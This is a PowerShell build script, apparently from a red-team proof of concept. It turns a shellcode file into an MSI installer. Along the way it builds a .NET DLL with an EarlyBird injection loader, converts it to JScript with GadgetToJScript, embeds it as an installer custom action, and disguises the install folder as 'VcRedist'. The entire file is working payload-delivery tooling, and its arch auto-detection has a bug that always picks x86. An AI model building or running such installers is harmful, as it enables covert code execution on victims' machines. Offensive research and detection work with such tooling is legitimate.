param(
    [string]$Shellcode,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist'
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x86" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

# Resolve shellcode path
if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

Write-Host "`n[+] Shellcode   : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch        : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir  : $InstallDir" -ForegroundColor Cyan

$loader       = Join-Path $baseDir "loader\generateLoader.py"
$gadget2js    = Join-Path $baseDir "tools\GadgetToJScript\GadgetToJScript.exe"
$candle       = Join-Path $baseDir "tools\wix\candle.exe"
$light        = Join-Path $baseDir "tools\wix\light.exe"
$python       = "uv"

$buildDir     = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc       = Join-Path $pocDir "src\poc-2-jscript.wxs"
$wxsBuild     = Join-Path $buildDir "poc-2-jscript.wxs"
$msiOut       = Join-Path $buildDir "poc-2-jscript.msi"
$tempDll      = Join-Path $buildDir "gadget_loader.dll"
$tempJsBase   = Join-Path $buildDir "gadget_output"
$payloadJs    = Join-Path $buildDir "payload.js"

# Step 1: Build .NET DLL with EarlyBird injection
Write-Host "`n[+] Step 1: Building .NET DLL with EarlyBird shellcode loader..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $tempDll -c $Arch -dv v4 -t earlybird

# Step 2: Convert DLL to JScript via GadgetToJScript
Write-Host "`n[+] Step 2: Converting .NET DLL to JScript via GadgetToJScript..." -ForegroundColor Green
& $gadget2js -a $tempDll -w js -b -o $tempJsBase

$jsFile = "$tempJsBase.js"
if (-not (Test-Path $jsFile)) {
    Write-Error "GadgetToJScript failed - no output .js file produced."
    exit 1
}

# Step 3: Wrap GadgetToJScript output in a function for MSI Binary table CustomAction
Write-Host "`n[+] Step 3: Wrapping JScript in RunPayload() function..." -ForegroundColor Green
$jsRaw = Get-Content $jsFile -Raw
$wrappedJs = "function RunPayload() {`r`n$jsRaw`r`n}"
Set-Content -Path $payloadJs -Value $wrappedJs -Encoding ASCII

# Step 4: Prepare WXS with fresh GUIDs
Write-Host "`n[+] Step 4: Preparing WXS with fresh GUIDs..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$componentGuid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 5: Compile
Write-Host "`n[+] Step 5: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 6: Link
Write-Host "`n[+] Step 6: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

# Cleanup temp files
Remove-Item $tempDll -Force -ErrorAction SilentlyContinue
Remove-Item $jsFile -Force -ErrorAction SilentlyContinue
#Remove-Item $payloadJs -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
